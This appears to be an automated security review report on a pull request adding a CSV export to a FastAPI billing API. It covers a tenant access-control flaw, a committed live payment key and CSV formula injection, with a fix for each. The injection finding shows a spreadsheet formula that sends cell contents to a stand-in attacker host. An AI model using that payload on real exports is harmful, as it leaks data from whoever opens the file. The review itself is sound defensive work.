# Security Shadow Report — acme/billing-api · PR #128 "Add CSV export for tenant admins"

**Verdict: BLOCK RELEASE**

> One new endpoint is missing a tenant/ownership check (High) and a live API key was committed in a config file (High). Both must be fixed before merge.

| | |
|---|---|
| Scope | `origin/main...HEAD` (`range`, 6 files, +142 / -9) |
| Reviewed | 2026-12-19 · branch `feat/csv-export` · head `9c41e7a` |
| Stack | Python (FastAPI), GitHub Actions |
| Scanners run | `bandit` (clean on changed files); gaps: `gitleaks`, `semgrep`, `pip-audit` not installed |

## 1. Summary

| ID | Severity | Confidence | Category / CWE | Location | Title |
|---|---|---|---|---|---|
| SS-01 | High | High | Broken access control · CWE-639 | `app/api/exports.py:23` | CSV export trusts `tenant_id` from query string |
| SS-02 | High | High | Hardcoded credential · CWE-798 | `app/config.py:7` | Live payment-provider API key committed |
| SS-03 | Medium | Medium | Input handling · CWE-1236 | `app/api/exports.py:31` | CSV formula injection in exported user names |

**Finding count:** Critical 0 · High 2 · Medium 1 · Low 0 · Info 0
**Pre-existing observations:** 1 (out of scope, does not affect verdict)

---

## 2. Findings

### SS-01 — CSV export trusts `tenant_id` from query string

- **Severity / confidence:** High / High
- **Category / CWE:** Broken access control (tenant isolation) · CWE-639, CWE-862
- **Location:** `app/api/exports.py:20-33` (new file)
- **Introduced by:** new endpoint `GET /api/exports/users` in hunk `@@ -0,0 +18,32 @@`

**Root cause.** The handler requires a valid session (`@login_required`) but reads the tenant to export from `request.query_params["tenant_id"]` instead of the authenticated user's tenant, and never checks that the caller is an admin.

**Attack scenario.**
1. Any authenticated customer calls `GET /api/exports/users?tenant_id=<victim tenant id>`.
2. The handler queries all users of that tenant and streams their email, phone, and billing address as CSV.
3. Tenant IDs are sequential integers and appear in public URLs, so they are guessable.

**Evidence.**
```python
# app/api/exports.py:20-28 (new)
@router.get("/exports/users")
@login_required
def export_users(request, db=Depends(get_db)):
    tenant_id = request.query_params.get("tenant_id")   # attacker-controlled
    rows = db.execute(select(User).where(User.tenant_id == tenant_id)).scalars()
    return csv_response(rows)
```

**Fix.**
```diff
 @router.get("/exports/users")
 @login_required
+@requires_role("admin")
-def export_users(request, db=Depends(get_db)):
-    tenant_id = request.query_params.get("tenant_id")   # attacker-controlled
-    rows = db.execute(select(User).where(User.tenant_id == tenant_id)).scalars()
+def export_users(request, db=Depends(get_db), current_user=Depends(current_user)):
+    rows = db.execute(
+        select(User).where(User.tenant_id == current_user.tenant_id)
+    ).scalars()
     return csv_response(rows)
```

**Regression test.** Add tests: (a) non-admin member gets `403`; (b) tenant A admin passing `tenant_id` of tenant B receives only tenant A rows (or `403` if strict rejection is preferred).

**Verification.** Re-run the new tests plus existing tenant-isolation suite; grep for other new uses of `request.query_params["tenant_id"]`.

---

### SS-02 — Live payment-provider API key committed

- **Severity / confidence:** High / High
- **Category / CWE:** Hardcoded credential · CWE-798, CWE-312
- **Location:** `app/config.py:7` (modified)
- **Introduced by:** added line in hunk `@@ -4,6 +4,8 @@`

**Root cause.** The change replaces the env lookup with a literal key: `PAYMENT_API_KEY = "sk_live_[REDACTED]"`. The file is tracked by git, so the key is now in branch history.

**Attack scenario.** Anyone with repository read access (employees, CI logs, future public release) can use the key against the payment provider's API to create charges, read customer payment methods, or issue refunds, depending on key scope.

**Evidence.** `app/config.py:7` — assignment of a `sk_live_` value; removed line was `PAYMENT_API_KEY = os.environ["PAYMENT_API_KEY"]`.

**Fix.**
1. **Revoke and rotate the key now** (deleting the line is not enough — rewrite/clean history and remove CI artifacts/logs).
2. Restore environment loading and add a startup check that fails closed when the variable is missing.
```diff
-PAYMENT_API_KEY = "sk_live_[REDACTED]"
+PAYMENT_API_KEY = os.environ["PAYMENT_API_KEY"]
```
3. Add `gitleaks` / push protection to the repo so future commits are blocked.

**Regression test.** Unit test that importing `app.config` without `PAYMENT_API_KEY` raises a clear configuration error.

**Verification.** Confirm the old key returns `401` at the provider; confirm `git grep -n "sk_live_"` returns nothing after history cleanup.

---

### SS-03 — CSV formula injection in exported user names

- **Severity / confidence:** Medium / Medium
- **Category / CWE:** CSV injection · CWE-1236
- **Location:** `app/api/exports.py:31`
- **Introduced by:** same new file as SS-01

**Root cause.** User-controlled `full_name` is written to CSV without escaping leading `=`, `+`, `-`, `@` characters. (Confidence Medium: impact depends on whether admins open exports in Excel/Sheets.)

**Attack scenario.** A user sets their display name to `=HYPERLINK("https://evil.example/steal?d="&A1,"click")`. When an admin opens the exported CSV in a spreadsheet, the formula executes and can exfiltrate neighboring cells or run DDE payloads on older Excel.

**Evidence.** `app/api/exports.py:31` — `writer.writerow([u.email, u.full_name, u.phone])` with no prefix guard; `full_name` is editable via `PATCH /api/me` (existing endpoint).

**Fix.** Prefix cells starting with `=`, `+`, `-`, `@`, tab, or CR with a single quote (or a space) before writing; apply to `full_name` and any other user-controlled column.

**Regression test.** Table-driven test that names like `=1+1`, `+cmd`, `-2+3`, `@SUM(A1)` are exported with a leading `'`.

**Verification.** Open the test CSV in a spreadsheet and confirm cells render as text.

---

## 3. Pre-existing observations (out of scope)

- `app/api/exports.py:12` (copied helper from `app/utils/csv.py:9`) — existing CSV helper uses `csv.writer` with default lineterminator; harmless, no change needed.

---

## 4. Coverage matrix

| # | Category | Status | Notes |
|---|---|---|---|
| 1 | Secrets & credentials | findings | SS-02 |
| 2 | AuthN / AuthZ / tenancy | findings | SS-01 |
| 3 | Injection & input handling | findings | SS-03; no SQL/shell sinks added |
| 4 | SSRF / redirects / webhooks | clear | no outbound requests added |
| 5 | Crypto & data protection | clear | no crypto changes; export over HTTPS |
| 6 | Sessions / cookies / CORS | clear | no changes |
| 7 | Business logic & race conditions | clear | read-only export; pagination bounded at 10k rows |
| 8 | Dependencies & supply chain | clear | no manifest/lockfile changes |
| 9 | CI/CD & release pipeline | clear | `.github/workflows/ci.yml` change only bumps test timeout; no permission/trigger change |
| 10 | Containers / IaC / cloud | n/a | no infra changes |
| 11 | Smart contracts | n/a | no contract changes |
| 12 | Frontend exposure | n/a | no frontend changes |
| 13 | Error handling & logging | clear | export does not log row contents |
| 14 | Tests | clear | new tests added; no existing tests weakened |

---

## 5. Scanners and gaps

- **Ran:** `bandit -q -r app/api/exports.py app/config.py` → 0 issues (does not detect CWE-639/1236; manual findings above stand).
- **Not installed:** `gitleaks`, `semgrep`, `pip-audit` — SS-02 was found manually. Install `gitleaks` + enable secret push protection as a follow-up.
- **Heuristic signals from `shadow_scope.py`:** 9 (3 high, 4 review, 2 info). All were verified in context; `SC*` rules were not applicable.

---

## 6. Next steps

1. Rotate `PAYMENT_API_KEY` (SS-02) and clean the key from git history.
2. Apply the SS-01 and SS-03 patches with their regression tests.
3. Re-run Security Shadow on the updated diff; expected verdict after fixes: `PASS`.
